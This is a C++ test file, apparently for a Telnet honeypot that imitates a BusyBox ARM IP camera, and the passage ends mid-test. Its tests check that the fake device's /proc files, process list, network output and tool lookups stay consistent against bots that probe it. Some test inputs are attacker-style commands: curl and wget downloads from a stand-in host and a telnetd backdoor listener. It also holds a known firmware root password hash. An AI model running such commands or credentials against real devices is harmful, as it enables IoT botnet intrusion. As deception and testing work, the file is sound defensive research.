// The camera behind the Telnet persona: its files, the applets its BusyBox
// was built with, and the commands, which must all tell the same story.
//
// A bot on port 23 reads /proc/cpuinfo and the ELF header of /bin/echo to
// choose a binary, `which` and `command -v` to choose a downloader, and
// /proc/mounts to choose a directory. A device whose answers disagree, or
// that leaks the Ubuntu host the sensor runs on, is a honeypot.

#include <arapuca/ssh/shell.hpp>
#include <arapuca/ssh/vfs.hpp>
#include <arapuca/telnet/busybox.hpp>
#include <arapuca/telnet/device.hpp>
#include <arapuca/telnet/session_registry.hpp>

#include "command_lookup_probe.hpp"

#include <gtest/gtest.h>

#include <algorithm>
#include <array>
#include <chrono>
#include <cstdint>
#include <cstdlib>
#include <ctime>
#include <format>
#include <initializer_list>
#include <regex>
#include <set>
#include <sstream>
#include <string>
#include <utility>
#include <vector>

namespace {

using arapuca::ssh::CommandRegistry;
using arapuca::ssh::Persona;
using arapuca::ssh::Shell;
using arapuca::ssh::ShellContext;
using arapuca::ssh::Vfs;

const CommandRegistry& registry() {
    static const CommandRegistry kRegistry = arapuca::telnet::busybox_registry();
    return kRegistry;
}

Vfs device_files() {
    return Vfs::from_file(std::string(ARAPUCA_CONFIG_DIR) + "/telnet_filesystem.yaml");
}

Shell make() {
    ShellContext context;
    context.persona = Persona::Busybox;
    context.cwd = "/";
    context.hostname = "LocalHost";
    context.local_port = 23;
    context.client_address = "203.0.113.7";
    context.client_port = 40000;
    context.vfs = device_files();
    return {registry(), std::move(context)};
}

/// A Telnet login as the service makes one: the camera's pids, its /proc
/// entries and its clock. `device_ip` is the camera's address on its LAN;
/// the default is the one the firmware ships with.
Shell make_session(std::string_view device_ip = "192.168.1.10", std::string_view mac_address = "") {
    ShellContext context;
    context.persona = Persona::Busybox;
    context.cwd = "/";
    context.hostname = "LocalHost";
    context.device_ip = std::string(device_ip);
    context.mac_address = std::string(mac_address);
    context.local_port = 23;
    context.client_address = "203.0.113.7";
    context.client_port = 40000;
    context.vfs = device_files();
    arapuca::telnet::start_device_session(context);
    return {registry(), std::move(context)};
}

std::string run(Shell& shell, const std::string& line) {
    const auto result = shell.execute(line);
    return result.output + result.error;
}

std::vector<std::string> lines_of(const std::string& text) {
    std::vector<std::string> out;
    std::istringstream in(text);
    for (std::string line; std::getline(in, line);) {
        out.push_back(line);
    }
    return out;
}

/// Every path in the tree, links included and not followed.
std::vector<std::string> all_paths(const Vfs& vfs) {
    std::vector<std::string> out;
    std::vector<std::string> pending = {"/"};
    while (!pending.empty()) {
        const std::string dir = pending.back();
        pending.pop_back();
        for (const auto& name : vfs.list(dir)) {
            std::string path = (dir == "/" ? "" : dir) + "/" + name;
            const auto* node = vfs.find_link(path);
            if (node != nullptr && node->is_directory) {
                pending.push_back(path);
            }
            out.push_back(std::move(path));
        }
    }
    return out;
}

/// What is wrong with the ELF header of the program at `path`, if anything:
/// it must be a 32-bit little-endian ARM EABI5 file.
std::string arm_header_problem(const Vfs& files, const std::string& path) {
    const auto* node = files.find(path);
    if (node == nullptr || node->content.size() < 52) {
        return path + ": missing or short";
    }
    const std::string& bytes = node->content;
    const bool arm = bytes.starts_with(
                         "\x7f"
                         "ELF") &&
                     bytes[4] == 1 && bytes[5] == 1 && bytes[18] == 0x28 && bytes[39] == 0x05;
    return arm ? std::string() : path + ": not an ARM EABI5 header";
}

/// The names in `names` whose run does not end in ash's "not found".
std::vector<std::string> names_that_run(Shell& shell, std::initializer_list<const char*> names) {
    std::vector<std::string> out;
    for (const char* name : names) {
        std::string line = name;
        line += " true; echo $?";
        std::string expected = "-sh: ";
        expected += name;
        expected += ": not found\n127\n";
        if (run(shell, line) != expected) {
            out.emplace_back(name);
        }
    }
    return out;
}

/// The names in `names` that `which` finds or that run.
std::vector<std::string> names_found(Shell& shell, std::initializer_list<const char*> names) {
    std::vector<std::string> out;
    for (const char* name : names) {
        std::string which = "which ";
        which += name;
        which += "; echo $?";
        std::string bare = name;
        bare += " >/dev/null 2>&1; echo $?";
        if (run(shell, which) != "1\n" || run(shell, bare) != "127\n") {
            out.emplace_back(name);
        }
    }
    return out;
}

/// The problems of one ELF file's header against its own size.
std::string header_size_problem(const std::string& path, const arapuca::ssh::VfsNode& node) {
    const auto byte = [&](std::size_t i) {
        return static_cast<std::uint32_t>(static_cast<unsigned char>(node.content.at(i)));
    };
    const std::uint32_t type = byte(16);
    const std::uint32_t shoff = byte(32) | byte(33) << 8U | byte(34) << 16U | byte(35) << 24U;
    const std::uint32_t shnum = byte(48);
    if (type != (path.find(".so") != std::string::npos ? 3U : 2U)) {
        return path + ": wrong e_type";
    }
    if (shoff + shnum * 40U != node.size()) {
        return path + ": section table does not end the file";
    }
    return {};
}

TEST(TelnetDevice, EveryAppletIsALinkWhereBusyboxInstallsIt) {
    auto shell = make();
    const Vfs files = device_files();
    std::set<std::string> listed;
    for (const auto& entry : lines_of(run(shell, "busybox --list-full"))) {
        const std::string path = "/" + entry;
        listed.insert(path);
        EXPECT_EQ(files.canonical(path, true), "/bin/busybox") << path;
        EXPECT_TRUE(registry().is_applet(path.substr(path.rfind('/') + 1))) << path;
    }
    // And no link to the binary that the binary does not list.
    for (const auto& path : all_paths(files)) {
        const auto* node = files.find_link(path);
        if (node != nullptr && node->is_link() && files.canonical(path, true) == "/bin/busybox") {
            EXPECT_TRUE(listed.contains(path)) << path;
        }
    }
}

TEST(TelnetDevice, ProgramsAreArmBinariesForTheCpuThatProcSays) {
    const Vfs files = device_files();
    for (const char* path : {"/bin/echo", "/bin/busybox", "/usr/bin/Sofia", "/lib/libc.so.0"}) {
        EXPECT_EQ(arm_header_problem(files, path), "");
    }
}

TEST(TelnetDevice, UnameAndProcAgreeOnCpuAndKernel) {
    auto shell = make();
    EXPECT_EQ(run(shell, "uname -m"), "armv5tejl\n");
    EXPECT_EQ(run(shell, "grep -c ARM926EJ-S /proc/cpuinfo"), "1\n");
    EXPECT_EQ(run(shell, "grep -c ^processor /proc/cpuinfo"), "0\n");  // 3.4, one core
    // uname and /proc/version name the same kernel build.
    EXPECT_EQ(run(shell, "uname -r"), "3.4.35\n");
    const std::string version = run(shell, "cat /proc/version");
    EXPECT_NE(version.find("Linux version 3.4.35 "), std::string::npos);
    const std::string build = run(shell, "uname -v");
    EXPECT_NE(version.find(build.substr(0, build.size() - 1) + "\n"), std::string::npos);
}

TEST(TelnetDevice, WhichFindsWhatRunsAndNothingElse) {
    auto shell = make();
    EXPECT_EQ(run(shell, "which ls wget; echo $?"), "/bin/ls\n/usr/bin/wget\n0\n");
    EXPECT_EQ(run(shell, "which python3 perl gcc; echo $?"), "1\n");
    EXPECT_EQ(run(shell, "command -v wget; command -v python3; echo $?"), "/usr/bin/wget\n127\n");
    EXPECT_EQ(run(shell, "type ls"), "ls is /bin/ls\n");
    EXPECT_EQ(run(shell, "python3 -V; echo $?"), "-sh: python3: not found\n127\n");
    EXPECT_EQ(run(shell, "/usr/bin/python3; echo $?"), "-sh: /usr/bin/python3: not found\n127\n");
    // Ubuntu tools the shell answers elsewhere are not on the camera.
    EXPECT_EQ(
        names_found(shell, {"lscpu", "nproc", "sudo", "apt", "systemctl", "base64", "hexdump"}),
        std::vector<std::string>{});
    // curl is a file on this firmware, so it runs and its download is seen.
    EXPECT_EQ(run(shell, "which curl"), "/usr/bin/curl\n");
    EXPECT_EQ(shell.execute("curl -o /tmp/x http://192.0.2.1/x").urls.size(), 1U);
}

TEST(TelnetDevice, WhichFollowsTheSessionPath) {
    auto shell = make();
    EXPECT_EQ(run(shell, "PATH=/bin /usr/bin/which wget ls; echo $?"), "/bin/ls\n1\n");
    EXPECT_EQ(run(shell, "PATH=/bin; which; echo $?"), "-sh: which: not found\n127\n");
    EXPECT_EQ(run(shell, "PATH=/bin; wget; echo $?"), "-sh: wget: not found\n127\n");
    EXPECT_EQ(run(shell, "PATH=/usr/sbin:/usr/bin:/sbin:/bin; which -a sh"), "/bin/sh\n");
}

TEST(TelnetDevice, ARemovedProgramStopsRunning) {
    auto shell = make();
    // /usr is a read-only cramfs mount: its wget cannot be removed,
    // and it still runs. A program in a writable place, once removed,
    // stops running.
    EXPECT_EQ(run(shell, "rm /usr/bin/wget; echo $?"),
              "rm: can't remove '/usr/bin/wget': Read-only file system\n1\n");
    EXPECT_EQ(run(shell, "which wget"), "/usr/bin/wget\n");
    EXPECT_EQ(run(shell, "ln -s /bin/busybox /tmp/wget; rm /tmp/wget; /tmp/wget; echo $?"),
              "-sh: /tmp/wget: not found\n127\n");
}

TEST(TelnetDevice, ALinkToBusyboxRunsTheAppletItIsNamedAfter) {
    auto shell = make();
    EXPECT_EQ(run(shell, "ln -s /bin/busybox /tmp/echo; /tmp/echo hi"), "hi\n");
    EXPECT_EQ(run(shell, "ln -s /bin/busybox /tmp/foo; /tmp/foo; echo $?"),
              "foo: applet not found\n127\n");
    // busybox NAME runs only what the binary was built with.
    EXPECT_EQ(run(shell, "busybox curl; echo $?"), "curl: applet not found\n127\n");
    EXPECT_EQ(run(shell, "busybox echo ok"), "ok\n");
}

TEST(TelnetDevice, OnlyAsh119BuiltinsRunWithoutAFile) {
    auto shell = make();
    EXPECT_EQ(
        names_that_run(shell, {"xargs", "nohup", "timeout", "nice", "setsid", "usleep", "time"}),
        std::vector<std::string>{});
    EXPECT_EQ(run(shell, "type bash; echo $?"), "bash: not found\n127\n");
    EXPECT_EQ(run(shell, "command -v bash; echo $?"), "127\n");
    EXPECT_EQ(run(shell, "type echo cd"), "echo is a shell builtin\ncd is a shell builtin\n");
    // env and sh are programs: they run from their files and not without.
    EXPECT_EQ(run(shell, "env | grep -c ^PATH="), "1\n");
    EXPECT_EQ(run(shell, "PATH=/bin; env; echo $?"), "-sh: env: not found\n127\n");
    EXPECT_EQ(run(shell, "sh -c 'echo in'"), "in\n");
    EXPECT_EQ(run(shell, "PATH=/usr/bin; sh -c 'echo in'; echo $?"), "-sh: sh: not found\n127\n");
}

TEST(TelnetDevice, ACopyOfBusyboxActsAsBusybox) {
    auto shell = make();
    EXPECT_EQ(run(shell, "cp /bin/busybox /tmp/bb; /tmp/bb wget http://192.0.2.1/x; echo $?"),
              "bb: applet not found\n127\n");
    EXPECT_EQ(run(shell, "cp /bin/busybox /tmp/busybox2; /tmp/busybox2 echo hi"), "hi\n");
    EXPECT_EQ(run(shell, "cp /bin/busybox /tmp/wget; cd /tmp; ./wget >/dev/null 2>&1; echo $?"),
              "1\n");
    // Another program of the firmware is not BusyBox.
    EXPECT_EQ(run(shell, "/usr/bin/Sofia; echo $?"), "0\n");
}

TEST(TelnetDevice, LibrariesAreSharedObjectsAndHeadersFitTheFile) {
    const Vfs files = device_files();
    std::set<std::string> headers;
    std::vector<std::string> problems;
    for (const auto& path : all_paths(files)) {
        const auto* node = files.find_link(path);
        if (node == nullptr || node->is_link() ||
            !node->content.starts_with("\x7f"
                                       "ELF")) {
            continue;
        }
        if (auto problem = header_size_problem(path, *node); !problem.empty()) {
            problems.push_back(std::move(problem));
        }
        if (!headers.insert(node->content).second) {
            problems.push_back(path + ": looks like another file");
        }
    }
    EXPECT_EQ(problems, std::vector<std::string>{});
    EXPECT_GE(headers.size(), 10U);
}

TEST(TelnetDevice, AFileWithoutTheExecuteBitIsRefused) {
    auto shell = make();
    EXPECT_EQ(run(shell, "echo 'echo ran' > /tmp/y; PATH=/tmp:/bin; y; echo $?"),
              "-sh: y: Permission denied\n126\n");
    EXPECT_EQ(run(shell, "chmod +x /tmp/y; y"), "ran\n");
}

TEST(TelnetDevice, WhichWithoutAPathUsesTheBusyboxDefault) {
    auto shell = make();
    EXPECT_EQ(run(shell, "unset PATH; /usr/bin/which ifconfig wget"),
              "/sbin/ifconfig\n/usr/bin/wget\n");
}

TEST(TelnetDevice, ProcNetTcpIsTheCameraWithTheAttackerConnected) {
    auto shell = make();
    const std::string table = run(shell, "cat /proc/net/tcp");
    std::vector<std::string> missing;
    for (const char* port : {"00000000:0017 ",
                             "00000000:0050 ",
                             "00000000:022A ",
                             "00000000:8707 ",
                             "00000000:22C3 "}) {
        if (table.find(port) == std::string::npos) {
            missing.emplace_back(port);
        }
    }
    EXPECT_EQ(missing, std::vector<std::string>{});
    EXPECT_EQ(table.find(":0016 "), std::string::npos);  // no sshd on the camera
}

// L17: /proc/net/udp uses the same order and slot numbering as
// /proc/net/tcp: listeners in port & 31 bucket order, rows numbered
// from 0, not buckets of a 256 entry hash.
TEST(TelnetDevice, ProcNetUdpSharesTcpHashOrderAndRowNumbers) {
    auto shell = make_session();
    const std::string table = run(shell, "cat /proc/net/udp");
    const std::string first = "    0: 00000000:8709 ";
    const std::string second = "    1: 00000000:0E76 ";
    EXPECT_NE(std::string::npos, table.find(first)) << table;
    EXPECT_NE(std::string::npos, table.find(second)) << table;
    EXPECT_LT(table.find(first), table.find(second));
}

TEST(TelnetDevice, ProcNetTcpIsInKernelOrderWithEvenLines) {
    auto shell = make();
    const std::string table = run(shell, "cat /proc/net/tcp");
    // Listeners in hash bucket order (port & 31), then the connection.
    EXPECT_LT(table.find(":22C3 "), table.find(":8707 "));
    EXPECT_LT(table.find(":8707 "), table.find(":022A "));
    EXPECT_LT(table.find(":022A "), table.find(":0050 "));
    EXPECT_LT(table.find(":0050 "), table.find("00000000:0017 "));
    // 203.0.113.7:40000 talking to 192.168.1.10:23
    EXPECT_NE(table.find("0A01A8C0:0017 077100CB:9C40 01"), std::string::npos);
    std::set<std::size_t> widths;
    for (const auto& line : lines_of(table)) {
        widths.insert(line.size());
    }
    EXPECT_EQ(widths, std::set<std::size_t>{149});
}

TEST(TelnetDevice, ProcSelfStatusIsKernel34) {
    auto shell = make();
    const std::string status = run(shell, "cat /proc/self/status");
    EXPECT_NE(status.find("Name:\tcat\n"), std::string::npos);
    EXPECT_NE(status.find("CapBnd:\t0000000fffffffff\n"), std::string::npos);
    EXPECT_NE(status.find("Cpus_allowed_list:\t0\n"), std::string::npos);
    for (const char* later : {"Umask", "NSpid", "Seccomp", "Speculation", "THP_enabled"}) {
        EXPECT_EQ(status.find(later), std::string::npos) << later;
    }
}

TEST(TelnetDevice, MountsNameWritableDirectoriesThatAccept) {
    auto shell = make();
    const std::string mounts =
        run(shell, "grep -E ' (tmpfs|jffs2) rw' /proc/mounts | cut -d' ' -f2");
    EXPECT_EQ(mounts, "/dev\n/var\n/mnt/mtd\n");
    for (const auto& dir : lines_of(mounts)) {
        std::string line = "echo x > ";
        line += dir;
        line += "/.t && cat ";
        line += dir;
        line += "/.t";
        EXPECT_EQ(run(shell, line), "x\n") << dir;
    }
    EXPECT_EQ(run(shell, "echo y > /tmp/.t && cat /var/tmp/.t"), "y\n");  // /tmp is var/tmp
}

TEST(TelnetDevice, NothingOfTheUbuntuHostIsInTheFiles) {
    const Vfs files = device_files();
    const std::vector<std::string> paths = all_paths(files);
    ASSERT_GT(paths.size(), 100U);
    static constexpr std::array<const char*, 9> kHostWords = {
        "buntu", "x86_64", "systemd", "vda", "ens3", "postgres", "nginx", "deploy", "GNU/Linux"};
    for (const auto& path : paths) {
        const auto* node = files.find_link(path);
        ASSERT_NE(node, nullptr) << path;
        for (const char* word : kHostWords) {
            EXPECT_EQ(node->content.find(word), std::string::npos) << path << ": " << word;
        }
    }
}

TEST(TelnetDevice, PasswdHoldsTheFirmwareRootHash) {
    auto shell = make();
    // DES crypt of xc3511, the line every XiongMai firmware ships.
    EXPECT_EQ(run(shell, "cat /etc/passwd"),
              "root:absxcfbgXtb3o:0:0:root:/:/bin/sh\n"
              "admin:*:1000:1000:admin:/:/bin/sh\n");
}

// --- The running camera: ps, top, free, df, uptime, the network ----------

TEST(TelnetDevice, PsIsBusybox119WithoutOptionsAndShowsTheSession) {
    Shell shell = make_session();
    const std::string pid = run(shell, "echo $$");
    const auto lines = lines_of(run(shell, "ps"));
    ASSERT_GT(lines.size(), 20U);
    EXPECT_EQ("  PID USER       VSZ STAT COMMAND", lines.front());
    EXPECT_EQ("    1 root      1236 S    init", lines[1]);
    EXPECT_EQ("    2 root         0 SW   [kthreadd]", lines[2]);
    const std::string shell_pid = pid.substr(0, pid.size() - 1);
    EXPECT_EQ(std::format("{:5} root      1240 S    -sh", std::stoi(shell_pid)),
              lines[lines.size() - 2]);
    // The echo above is a foreground builtin, and it takes a pid like any
    // other command (H11), so ps is two past the shell, not one.
    EXPECT_EQ(std::format("{:5} root      1236 R    ps", std::stoi(shell_pid) + 2), lines.back());
}

TEST(TelnetDevice, PsReadsNoOptionsAndCutsAt79Columns) {
    Shell shell = make_session();
    const auto lines = lines_of(run(shell, "ps"));
    EXPECT_LE(std::ranges::max(lines, {}, &std::string::size).size(), 78U);
    // No options are parsed: ps aux is ps with other arguments on its line.
    const auto aux = lines_of(run(shell, "ps aux"));
    ASSERT_EQ(lines.size(), aux.size());
    EXPECT_TRUE(aux.back().ends_with(" R    ps aux"));
    EXPECT_NE(std::string::npos, run(shell, "ps").find("/usr/bin/Sofia"));
    EXPECT_NE(std::string::npos,
              run(shell, "ps --help").find("This version of ps accepts no options"));
}

// H11: a foreground builtin takes a pid like any other command. ps names
// its own pid on its last line, so a builtin between two ps runs moves the
// second ps by two pids, not one.
TEST(TelnetDevice, ForegroundBuiltinsTakeAPidLikeOtherCommands) {
    Shell shell = make_session();
    const auto first = lines_of(run(shell, "ps"));
    ASSERT_GE(first.size(), 2U);
    ASSERT_TRUE(first.back().ends_with(" ps"));
    const int first_pid = std::stoi(first.back().substr(0, 5));
    (void)run(shell, "echo hi");
    const auto second = lines_of(run(shell, "ps"));
    ASSERT_GE(second.size(), 2U);
    ASSERT_TRUE(second.back().ends_with(" ps"));
    EXPECT_EQ(first_pid + 2, std::stoi(second.back().substr(0, 5)));
}

TEST(TelnetDevice, EveryProcessPsShowsHasItsProcDirectory) {
    Shell shell = make_session();
    const auto lines = lines_of(run(shell, "ps"));
    // The last line is ps itself. Its directory exists while it runs and is
    // gone once it has exited, as on a real device; the loop used to skip
    // it without saying why. Both halves are checked here.
    ASSERT_GE(lines.size(), 2U);
    EXPECT_TRUE(lines.back().ends_with(" ps"));
    const std::string ps_pid = std::to_string(std::stoi(lines.back().substr(0, 5)));
    EXPECT_EQ("", run(shell, "cat /proc/" + ps_pid + "/comm 2>/dev/null"));
    EXPECT_EQ("cat\n", run(shell, "cat /proc/self/comm"));
    for (std::size_t i = 1; i + 1 < lines.size(); ++i) {
        const std::string pid = std::to_string(std::stoi(lines[i].substr(0, 5)));
        const std::string comm = run(shell, "cat /proc/" + pid + "/comm");
        EXPECT_FALSE(comm.empty()) << pid;
        EXPECT_EQ(comm.substr(0, comm.size() - 1),
                  run(shell, "cut -d' ' -f2 /proc/" + pid + "/stat | tr -d '()'")
                      .substr(0, comm.size() - 1));
    }
    EXPECT_EQ("/usr/bin/Sofia\n", run(shell, "ls -l /proc/418/exe | sed 's/.*-> //'"));
    // kill finds the camera's processes and nothing else.
    EXPECT_EQ("0\n", run(shell, "kill -0 418; echo $?"));
    EXPECT_EQ("1\n", run(shell, "kill -0 41124 2>/dev/null; echo $?"));
}

TEST(TelnetDevice, LoadavgCountsEveryThreadAndNamesTheLastPid) {
    Shell shell = make_session();
    const std::string pid = run(shell, "echo $$");
    // The echo is a foreground builtin and takes a pid (H11), so the next
    // pid after it is two past the shell, not one.
    const std::string next = std::to_string(std::stoi(pid) + 2);
    const std::string loadavg = run(shell, "cat /proc/loadavg");
    EXPECT_TRUE(loadavg.starts_with("0.") || loadavg.starts_with("1.")) << loadavg;
    EXPECT_TRUE(loadavg.ends_with(" 1/53 " + next + "\n")) << loadavg;
    EXPECT_NE(std::string::npos,
              run(shell, "cat /proc/self/status")
                  .find("Pid:\t" + std::to_string(std::stoi(next) + 1) + "\n"));
    EXPECT_NE(std::string::npos, run(shell, "cat /proc/418/status").find("Threads:\t23\n"));
}

// L12: stat prints the ignored-signal mask in decimal, status in hex,
// so the two files agree on the same mask. A kernel thread ignores
// every signal, as kthreadd does on real Linux.
TEST(TelnetDevice, KernelThreadSigIgnAgreesBetweenStatAndStatus) {
    Shell shell = make_session();
    EXPECT_EQ("18446744073709551615\n", run(shell, "cut -d' ' -f33 /proc/2/stat"));
    EXPECT_NE(std::string::npos,
              run(shell, "cat /proc/2/status").find("SigIgn:\tffffffffffffffff\n"));
    // A user process ignores nothing in either file.
    EXPECT_EQ("0\n", run(shell, "cut -d' ' -f33 /proc/418/stat"));
    EXPECT_NE(std::string::npos,
              run(shell, "cat /proc/418/status").find("SigIgn:\t0000000000000000\n"));
}

// L26: /proc/uptime and /proc/loadavg are rewritten before every
// command, so their stamps must be the camera's time, not the firmware
// build date they load with. A file nothing rewrites keeps its stamp.
TEST(TelnetDevice, RewrittenProcFilesCarryTheCurrentTime) {
    Shell shell = make_session();
    EXPECT_EQ(std::string::npos, run(shell, "ls -l /proc/uptime").find("2018"))
        << run(shell, "ls -l /proc/uptime");
    EXPECT_EQ(std::string::npos, run(shell, "ls -l /proc/loadavg").find("2018"));
    EXPECT_NE(std::string::npos, run(shell, "ls -l /etc/passwd").find("2018"));
}

TEST(TelnetDevice, LoadavgCountsTheDaemonsTheSessionStarted) {
    Shell shell = make_session();
    const auto tasks = [&shell] {
        const std::string line = run(shell, "cat /proc/loadavg");
        const auto slash = line.find('/');
        return std::stoi(line.substr(slash + 1));
    };
    const int before = tasks();
    (void)run(shell, "telnetd -p 4444");
    EXPECT_EQ(before + 1, tasks());
}

TEST(TelnetDevice, FreeIsSysinfoInKibAndAgreesWithMeminfo) {
    Shell shell = make_session();
    const std::string expected =
        "             total         used         free       shared      buffers\n"
        "Mem:         36588        32372         4216            0            0\n"
        "-/+ buffers:              32372         4216\n"
        "Swap:            0            0            0\n";
    EXPECT_EQ(expected, run(shell, "free"));
    EXPECT_EQ(expected, run(shell, "free -m"));  // no options in this build
    const std::string top = run(shell, "top -b -n1");
    EXPECT_NE(std::string::npos, top.find("Mem: 32372K used, 4216K free"));
    // top's own integer steps give Sofia 105.4% of the RAM, not 105.8.
    EXPECT_NE(std::string::npos,
              top.find("  418   409 root     S    38724105.4  4.6 /usr/bin/Sofia\n"));
    EXPECT_TRUE(top.ends_with("\n\n"));
    // Batch mode keeps the whole command line.
    EXPECT_NE(std::string::npos, top.find("/usr/bin/Sofia 127.0.0.1 9578 1\n"));
    EXPECT_EQ(run(shell, "top -b -n1 | head -n2"), run(shell, "top bn1 | head -n2"));
}

/// The lines of a df listing (after its header) whose device and mount
/// point /proc/mounts does not hold.
std::vector<std::string> df_lines_not_mounted(Shell& shell, const std::vector<std::string>& lines) {
    const std::string table = run(shell, "cat /proc/mounts");
    std::vector<std::string> missing;
    for (std::size_t i = 1; i < lines.size(); ++i) {
        std::istringstream in(lines[i]);
        std::string device;
        std::string dir;
        std::string ignored;
        in >> device >> ignored >> ignored >> ignored >> ignored >> dir;
        std::string entry = device;
        entry += ' ';
        entry += dir;
        entry += ' ';
        if (table.find(entry) == std::string::npos) {
            missing.push_back(lines[i]);
        }
    }
    return missing;
}

// L27: every frame re-reads the CPU line and the load, so frames differ;
// -n 0 stays one frame, as a fake shell must not loop forever the way
// real top's unlimited iterations would.
TEST(TelnetDevice, TopFramesDifferAndZeroFramesMeansOne) {
    Shell shell = make_session();
    EXPECT_EQ("1\n", run(shell, "top -b -n 0 | grep -c 'Load average: '"));
    EXPECT_EQ("2\n", run(shell, "top -b -n 2 | grep -c 'Load average: '"));
    EXPECT_EQ("2\n", run(shell, "top -b -n 2 | grep 'CPU:' | sort -u | wc -l"));
    const std::string loads = run(shell, "top -b -n 2 | grep 'Load average: '");
    EXPECT_NE(std::string::npos, loads.find("Load average: ")) << loads;
}

TEST(TelnetDevice, DfListsTheMountsThatHaveBlocks) {
    Shell shell = make_session();
    const auto lines = lines_of(run(shell, "df"));
    ASSERT_EQ(8U, lines.size());
    EXPECT_EQ("Filesystem           1K-blocks      Used Available Use% Mounted on", lines[0]);
    EXPECT_EQ("/dev/root                 3264      3264         0 100% /", lines[1]);
    EXPECT_EQ("/dev/mtdblock5             320       236        84  74% /mnt/mtd", lines[4]);
    // Each one is a line of /proc/mounts; proc, sysfs and devpts have no blocks.
    EXPECT_EQ(std::vector<std::string>{}, df_lines_not_mounted(shell, lines));
}

TEST(TelnetDevice, DfFindsTheMountOfAPath) {
    Shell shell = make_session();
    EXPECT_EQ("tmpfs                     8.0M      1.0M      7.0M  13% /var\n",
              lines_of(run(shell, "df -h"))[3] + "\n");
    EXPECT_EQ("tmpfs                     8192      1056      7136  13% /var\n",
              run(shell, "df /var/tmp | tail -n1"));
    EXPECT_EQ("df: /nowhere: can't find mount point\n", run(shell, "df /nowhere 2>&1 >/dev/null"));
    // statfs follows the link: /tmp is the tmpfs on /var.
    EXPECT_EQ("tmpfs                     8192      1056      7136  13% /var\n",
              run(shell, "df /tmp | tail -n1"));
    EXPECT_TRUE(
        run(shell, "df -i").starts_with("Filesystem              Inodes      Used Available"));
}

TEST(TelnetDevice, UptimeAndDateRunOnTheCameraClockInChinaTime) {
    Shell shell = make_session();
    const std::regex uptime(
        R"(^ \d\d:\d\d:\d\d up 5 days,  3:\d\d,  1 users,  load average: [0-9.]+, [0-9.]+, [0-9.]+\n$)");
    EXPECT_TRUE(std::regex_match(run(shell, "uptime"), uptime)) << run(shell, "uptime");
    EXPECT_TRUE(std::regex_match(run(shell, "cat /proc/uptime"),
                                 std::regex(R"(^4453\d\d\.\d\d 4410\d\d\.\d\d\n$)")));
    EXPECT_TRUE(std::regex_match(
        run(shell, "date"),
        std::regex(R"(^[A-Z][a-z]{2} [A-Z][a-z]{2} [ 1-3]\d \d\d:\d\d:\d\d CST 20\d\d\n$)")));
    const int local = std::stoi(run(shell, "date +%H"));
    const int utc = std::stoi(run(shell, "date -u +%H"));
    EXPECT_EQ((utc + 8) % 24, local);
    EXPECT_EQ("+0800\n", run(shell, "date +%z"));
    // %s is the real epoch, not one moved by the zone, and no flag before
    // Z lets the C library name the host's zone.
    const auto now = std::chrono::duration_cast<std::chrono::seconds>(
                         std::chrono::system_clock::now().time_since_epoch())
                         .count();
    EXPECT_LE(std::llabs(std::stoll(run(shell, "date +%s")) - now), 5);
    EXPECT_EQ("CST CST\n", run(shell, "date '+%^Z %#Z'"));
    EXPECT_EQ("date: invalid date 'xyz'\n", run(shell, "date xyz"));
}

TEST(TelnetDevice, WhoShowsTheAttackerOnTheTelnetPty) {
    Shell shell = make_session();
    EXPECT_TRUE(std::regex_match(
        run(shell, "who"),
        std::regex(
            R"(^root {12}pts/0 {11}00:00   [A-Z][a-z]{2} [ 1-3]\d \d\d:\d\d:\d\d  203\.0\.113\.7:40000\n$)")))
        << run(shell, "who");
}

TEST(TelnetDevice, TheNetworkCommandsTellOneStory) {
    Shell shell = make_session();
    const std::string ifconfig = run(shell, "ifconfig");
    EXPECT_TRUE(ifconfig.starts_with("eth0      Link encap:Ethernet  HWaddr "));
    EXPECT_NE(std::string::npos,
              ifconfig.find("inet addr:192.168.1.10  Bcast:192.168.1.255  Mask:255.255.255.0\n"));
    EXPECT_NE(std::string::npos, ifconfig.find("\nlo        Link encap:Local Loopback  \n"));
    EXPECT_NE(std::string::npos, ifconfig.find("MTU:16436"));  // Linux 3.4's loopback
    EXPECT_EQ("ifconfig: wlan0: error fetching interface information: Device not found\n",
              run(shell, "ifconfig wlan0"));
    EXPECT_NE(std::string::npos,
              run(shell, "ip addr")
                  .find("    inet 192.168.1.10/24 brd 192.168.1.255 scope global eth0\n"));
    EXPECT_EQ("default via 192.168.1.1 dev eth0 \n192.168.1.0/24 dev eth0  src 192.168.1.10 \n",
              run(shell, "ip route"));
    const std::string eth0 = run(shell, "ip addr show eth0");
    EXPECT_TRUE(eth0.starts_with("2: eth0: ")) << eth0;
    EXPECT_EQ(std::string::npos, eth0.find("lo:"));
    EXPECT_EQ(std::string::npos, run(shell, "ip -4 addr").find("link/ether"));
    EXPECT_EQ("ip: can't find device 'wlan0'\n", run(shell, "ip link show wlan0"));
    EXPECT_EQ("1.1.1.1 via 192.168.1.1 dev eth0  src 192.168.1.10 \n    cache \n",
              run(shell, "ip route get 1.1.1.1"));
    // netstat reads /proc/net/tcp: the attacker's own connection, then
    // with -a every port the camera listens on.
    EXPECT_NE(std::string::npos,
              run(shell, "netstat")
                  .find("tcp        0      0 192.168.1.10:23         "
                        "203.0.113.7:40000       ESTABLISHED \n"));
    const std::string all = run(shell, "netstat -an");
    for (const char* port : {":23 ", ":80 ", ":554 ", ":8899 ", ":34567 "}) {
        EXPECT_NE(std::string::npos, all.find(std::string("0.0.0.0") + port)) << port;
    }
    EXPECT_EQ(std::string::npos, run(shell, "netstat -lnt").find("ESTABLISHED"));
    EXPECT_NE(std::string::npos, run(shell, "netstat -rn").find("0.0.0.0         192.168.1.1"));
    EXPECT_NE(std::string::npos,
              run(shell, "cat /proc/net/route").find("eth0\t00000000\t0101A8C0"));
    EXPECT_NE(std::string::npos, run(shell, "cat /proc/net/dev").find("  eth0:"));
}

// The same story, told about another device: every network answer derives
// from the configured address, the gateway is the .1 of its /24 and the
// network its .0.
// The camera's Ethernet address is the sensor's own, from the persona
// configuration: ifconfig prints it as configured and ip lower cases it,
// and neither prints the showcase camera's.
TEST(TelnetDevice, TheNetworkCommandsFollowTheConfiguredMacAddress) {
    Shell shell = make_session("192.168.1.10", "00:12:12:34:56:78");
    EXPECT_NE(std::string::npos, run(shell, "ifconfig").find("HWaddr 00:12:12:34:56:78"));
    EXPECT_NE(std::string::npos, run(shell, "ip addr").find("link/ether 00:12:12:34:56:78"));
    EXPECT_EQ(std::string::npos, run(shell, "ifconfig").find("5A:8C:4E"));
    EXPECT_EQ("00:12:12:34:56:78\n", run(shell, "cat /sys/class/net/eth0/address"));
}

TEST(TelnetDevice, TheNetworkCommandsFollowTheConfiguredDeviceAddress) {
    Shell shell = make_session("10.20.30.40");
